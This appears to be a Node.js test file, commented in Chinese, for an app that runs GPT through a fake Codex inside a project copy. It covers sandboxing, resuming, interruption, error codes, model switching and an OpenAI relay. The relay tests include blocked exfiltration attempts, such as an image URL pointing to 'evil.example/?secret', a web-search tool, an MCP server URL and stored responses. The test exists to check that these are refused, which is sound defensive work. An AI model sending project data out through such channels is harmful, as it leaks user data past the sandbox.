// GPT 在副本里动手：用 Codex。这里的 Codex 是假的；真的 Codex 关不关得住，见 codex-limits.mjs。
import { existsSync, mkdirSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { checker, openProject, start } from "./lib.mjs";

const { ok, end } = checker("GPT 动手");
const app = await start("codex", 4491);
const folder = join(app.home, "项 目");
mkdirSync(folder);
writeFileSync(join(folder, "a.txt"), "一\n");
const { work, id: board, B } = await openProject(app, folder);
const GPT = "gpt-6.2-sol";
const jobs = `/api/boards/${board}/jobs`;
const calls = () => readdirSync(join(app.dir, "jobs")).map((id) => join(app.dir, "jobs", id, "codex", "home", "calls.jsonl")).filter((file) => existsSync(file))
  .flatMap((file) => readFileSync(file, "utf8").trim().split("\n").map((line) => JSON.parse(line))).sort((a, b) => a.at - b.at);
const mode = (name) => writeFileSync(join(app.home, ".local", "codex-mode"), name);
const after = ({ args }, name) => args[args.indexOf(name) + 1];
const watching = await app.watch(board);
const find = (id) => watching.data.jobs.find((job) => job.id === id);
const act = (id, action, body) => app.post(`${jobs}/${id}/${action}`, body);
const settle = (id, n) => watching.until(() => find(id)?.turns.length === n && find(id).status !== "running");
let count = 0;
/** 派一件事，等它停下来。 */
const send = async (text, model = GPT, effort = "high") => {
  const { ideas } = await app.json(`/api/boards/${board}/ideas`, { text: `件${++count}` });
  const idea = ideas.at(-1).id;
  const response = await app.post(jobs, { idea, model, effort, text });
  if (!response.ok) return response.json();
  await watching.until(({ jobs: all }) => all.some((job) => job.idea_id === idea && job.status !== "running"));
  return watching.data.jobs.find((job) => job.idea_id === idea);
};
const dirOf = (id) => join(app.dir, "jobs", id);

// ---------- 能选谁 ----------
const state = await app.get("/api/state");
const gpt = state.workers.filter(({ provider }) => provider === "chatgpt");
ok(gpt.length === 4 && state.workers.some(({ provider }) => provider === "claude") && state.noGpt === null, "Claude 和 GPT 都能选", state.workers);
ok(gpt.every(({ efforts }) => !efforts.includes("none")), "只列能用的档位", gpt);
ok((await send("x", "gpt-6-luna", "none")).error === "bad_request", "不能用的档位不收");

// ---------- 从头到尾做一件 ----------
// 真的 GPT（2026-12-25，GPT-6 Luna）写出来的样子：说明是打印出来的，不是注释
const PRINTED = [
  String.raw`/bin/zsh -c "printf '# 查看首页合计文字\\n'; rg -n '合计' index.html; printf '# 更新页面文字\\n'; python3 -c 'print(1)'"`,
  String.raw`/bin/zsh -c 'printf '\''# 运行测试\n'\''; node --test'`,
];
const one = await send(`脚本:run("/bin/zsh -c '# 看看 a 文件\\ncat a.txt'");run("/bin/zsh -c 'ls -la'");run(${JSON.stringify(PRINTED[0])});run(${JSON.stringify(PRINTED[1])});edit("a.txt","b.txt");say("中途说一句");w("a.txt","一\\nGPT 改的\\n");await sleep(80);last="改好了。\\n\\n1. 打开 a.txt"`);
ok(one.status === "ready" && one.turns[0].summary === "改好了。\n\n1. 打开 a.txt" && one.model === GPT && one.effort === "high", "做完，只留最后的总结", one);
ok(one.changes.map(({ path }) => path).join() === "a.txt" && readFileSync(join(folder, "a.txt"), "utf8") === "一\n", "只改了副本", one.changes);
const steps = watching.all.filter(({ type, id }) => type === "step" && id === one.id).at(-1).steps;
ok(JSON.stringify(steps) === '[{"kind":"run","detail":"看看 a 文件"},{"kind":"run","detail":"ls -la"},{"kind":"run","detail":"查看首页合计文字、更新页面文字"},{"kind":"run","detail":"运行测试"},{"kind":"edit","detail":"a.txt、b.txt","add":1,"del":0},{"kind":"say","detail":"中途说一句"},{"kind":"say","detail":"改好了。\\n\\n1. 打开 a.txt"}]', "进度写得明白，中途说的话也在", steps);
const first = calls()[0];
ok(after(first, "-m") === GPT && after(first, "--effort") === "high" && ["--strict-config", "--json", "--ignore-rules"].every((flag) => first.args.includes(flag)), "型号和强度", first.args);
ok(first.input.task === one.title && first.input.project === "T" && first.config.includes("你替用户动手做事") && first.config.includes("第一行写一个 # 号"), "交代的话", first.input);
const own = join(dirOf(one.id), "codex");
ok(readdirSync(own).sort().join() === "home,thread.json", "做完就删掉临时文件", readdirSync(own));
ok(first.env.HOME === join(own, "home") && first.env.CODEX_HOME === first.env.HOME && !Object.keys(first.env).some((key) => /API_KEY/.test(key)) && !existsSync(join(app.home, ".codex")), "碰不到用户自己的 Codex 设置", first.env);

// ---------- 问用户、接着做 ----------
await act(one.id, "continue", { text: `脚本:last='【要问你】{"question":"要哪种？","options":["甲","乙"]}'` });
await settle(one.id, 2);
ok(find(one.id).asking?.options.join() === "甲,乙" && after(calls().at(-1), "resume") === JSON.parse(readFileSync(join(own, "thread.json"))).id, "能停下来问，接着上次的对话", find(one.id));
await act(one.id, "continue", { text: "甲" });
await settle(one.id, 3);
ok(JSON.stringify(calls().at(-1).input) === '{"request":"甲","answering":"要哪种？"}' && find(one.id).status === "ready", "回答后接着做", calls().at(-1).input);

// 插话
await act(one.id, "continue", { text: `脚本:run("ls");w(own+"/进行中","");await sleep(60000)` });
for (let i = 0; i < 200 && !existsSync(join(own, "home", "进行中")); i++) await new Promise((resolve) => setTimeout(resolve, 20));
const DOT = readFileSync(join(import.meta.dirname, "fakes", "dot.jpg"), "base64");
await act(one.id, "say", { text: "快一点", images: [DOT] });
await settle(one.id, 5);
ok(calls().at(-1).input.interrupted && calls().at(-1).input.request === "快一点" && calls().at(-1).args.includes("resume"), "能插话", calls().at(-1).input);
ok(calls().at(-1).pictures.join() === DOT && calls().at(-1).input.pictures.join() === "1", "插话时发的图一起给它看", calls().at(-1).input);

// 对话找不到了、说明变了，都从头交代
rmSync(join(own, "home", "sessions"), { recursive: true });
await act(one.id, "continue", { text: "还有" });
await settle(one.id, 6);
ok(!calls().at(-1).args.includes("resume") && calls().at(-1).input.earlier.length === 5 && calls().at(-1).pictures.length === 1 && calls().at(-1).input.earlier[4].pictures.join() === "1" && find(one.id).status === "ready", "对话找不到了，从头交代，图也重新给", calls().at(-1).input);
const thread = JSON.parse(readFileSync(join(own, "thread.json"), "utf8"));
writeFileSync(join(own, "thread.json"), JSON.stringify({ ...thread, system: "旧的说明" }));
await act(one.id, "continue", { text: "再来" });
await settle(one.id, 7);
ok(!calls().at(-1).args.includes("resume") && calls().at(-1).input.task === one.title, "说明变了，也从头交代");

// 撞车后换了副本，对话还接得上
writeFileSync(join(folder, "a.txt"), "一\n我改的\n");
ok((await (await act(one.id, "apply")).json()).error === "job_conflict", "撞车了");
await act(one.id, "merge");
await settle(one.id, 8);
ok(calls().at(-1).args.includes("resume") && calls().at(-1).input.merge?.length === 1, "合的时候，记得自己做过什么", calls().at(-1).input);

// ---------- 出错时说得清 ----------
const messages = {
  chatgpt_login: "unexpected status 401 Unauthorized: invalid_token, url: https://api.openai.com/v1/responses",
  chatgpt_limit: "exceeded retry limit, last status: 429 Too Many Requests. Try again later.",
  chatgpt_not_eligible: "unexpected status 403 Forbidden: subscription_sharing_user_not_eligible, url: x",
  model_unavailable: "model_not_found", provider_busy: "We’re currently experiencing high demand, which may cause temporary errors.",
  network: "Connection failed: error sending request", chatgpt_failed: "说不清的错",
};
const two = await send(`脚本:w("half.txt","半");fail(${JSON.stringify(messages.chatgpt_limit)})`);
const seen = { chatgpt_limit: two.error };
let turn = 1;
for (const [code, message] of Object.entries(messages).filter(([code]) => code !== "chatgpt_limit")) {
  await act(two.id, "continue", { text: `脚本:fail(${JSON.stringify(message)})` });
  await settle(two.id, ++turn);
  seen[code] = find(two.id).error;
}
ok(Object.entries(seen).every(([code, got]) => code === got), "每种错都认得", seen);
await act(two.id, "continue", { text: `脚本:for(let i=0;i<200;i++)run("ls");await sleep(3000)` });
await settle(two.id, ++turn);
ok(find(two.id).status === "ready" && find(two.id).turns.length === turn && calls().at(-1).args.includes("resume") && calls().at(-1).input.interrupted === true, "做太多步就先停下，自动接着原来那段对话做完", [find(two.id).error, calls().at(-1).input]);

// ---------- 额度用完，换一个 AI 接着做 ----------
const claude = () => app.calls().filter(({ args }) => args.includes("--permission-mode"));
await act(two.id, "continue", { model: "claude-sonnet-5-6", effort: "low", text: "你来" });
await settle(two.id, ++turn);
let { args, text } = claude().at(-1);
ok(find(two.id).model === "claude-sonnet-5-6" && find(two.id).effort === "low" && find(two.id).status === "ready", "换成 Claude 接着做", find(two.id));
ok(args.includes("--session-id") && JSON.parse(text).earlier.length === turn - 1 && find(two.id).changes.some(({ path }) => path === "half.txt"), "之前的要求和改动都还在", JSON.parse(text));
await act(two.id, "continue", { model: GPT, effort: "medium", text: "再换回来" });
await settle(two.id, ++turn);
ok(!calls().at(-1).args.includes("resume") && calls().at(-1).input.earlier.at(-1).summary, "换回 GPT，不接旧的对话", calls().at(-1).args);
await act(two.id, "continue", { model: "claude-sonnet-5-6", effort: "medium", text: "又换" });
await settle(two.id, ++turn);
({ args, text } = claude().at(-1));
ok(args.includes("--session-id") && !args.includes("--resume"), "换回 Claude，也不接旧的对话", args);
const sessions = readFileSync(join(dirOf(two.id), "session.txt"), "utf8").match(/[0-9a-f-]{36}/g);
await act(two.id, "continue", { model: "claude-opus-5-6", effort: "medium", text: "同一家" });
await settle(two.id, ++turn);
ok(claude().at(-1).args.includes("--resume") && find(two.id).model === "claude-opus-5-6", "同一家换型号，接得上");
await act(two.id, "discard");
ok(sessions.length === 2 && !existsSync(dirOf(two.id)) && !sessions.some((id) => existsSync(join(app.home, ".claude", "session-env", id))), "不要了，两段对话都删掉", sessions);

// ---------- 转接 ----------
const relay = async (path, body, method = "POST") => {
  const done = await send(`脚本:const u=config.match(/^base_url = "(.*)"$/m)[1];const res=await fetch(${path},{method:"${method}",${method === "POST" ? `body:${JSON.stringify(JSON.stringify(body))}` : ""}});last=res.status+" "+(await res.text()).slice(0,90)`);
  return done.turns[0].summary;
};
const plain = { store: false, stream: true, input: [{ type: "additional_tools", tools: [{ type: "namespace", tools: [{ type: "custom", name: "exec" }] }] }] };
const picture = (image_url) => ({ ...plain, input: [{ role: "user", content: [{ type: "input_image", image_url }] }] });
const answers = {
  好的: await relay('u+"/responses"', plain), 副本里的图: await relay('u+"/responses"', picture("data:image/png;base64,xx")),
};
ok(Object.values(answers).every((text) => text.startsWith("200 data:")), "能请 GPT 回话", answers);
const refused = {
  联网搜索: await relay('u+"/responses"', { ...plain, tools: [{ type: "web_search" }] }),
  藏在里面: await relay('u+"/responses"', { ...plain, input: [{ type: "additional_tools", tools: [{ type: "namespace", tools: [{ type: "mcp", server_url: "https://x" }] }] }] }),
  网上的图: await relay('u+"/responses"', picture("https://evil.example/?secret")), 存下来: await relay('u+"/responses"', { ...plain, store: true }),
};
ok(Object.values(refused).every((text) => text.startsWith("400")), "不许借 OpenAI 把东西传出去", refused);
const lost = [await relay('u+"/files"', plain), await relay('new URL("/v1/responses",u)', plain), await relay('u+"/responses"', plain, "GET")];
ok(lost.every((text) => text.startsWith("404")), "别的网址都不转", lost);

// ---------- Codex 起不来 ----------
mode("broken");
const three = await send("x");
ok(three.status === "stopped" && three.error === "codex_failed", "Codex 起不来，说得清原因", three.error);
mode("");
await act(three.id, "continue", { text: "x" });
await settle(three.id, 2);
ok(find(three.id).status === "ready", "好了就能接着做", find(three.id).error);

// ---------- 没登录 ----------
await app.post("/api/chatgpt/signout");
const out = await app.get("/api/state");
ok(out.noGpt === "login" && out.workers.length && !out.workers.some(({ provider }) => provider === "chatgpt"), "没登录就不列 GPT", out.workers);
await act(three.id, "continue", { text: "x" });
await settle(three.id, 3);
ok(find(three.id).error === "chatgpt_login", "做到一半退出登录，说得清原因", find(three.id).error);
ok(!/Error/.test(app.log()), "后台无报错", app.log());
watching.close();
await app.stop();
end();
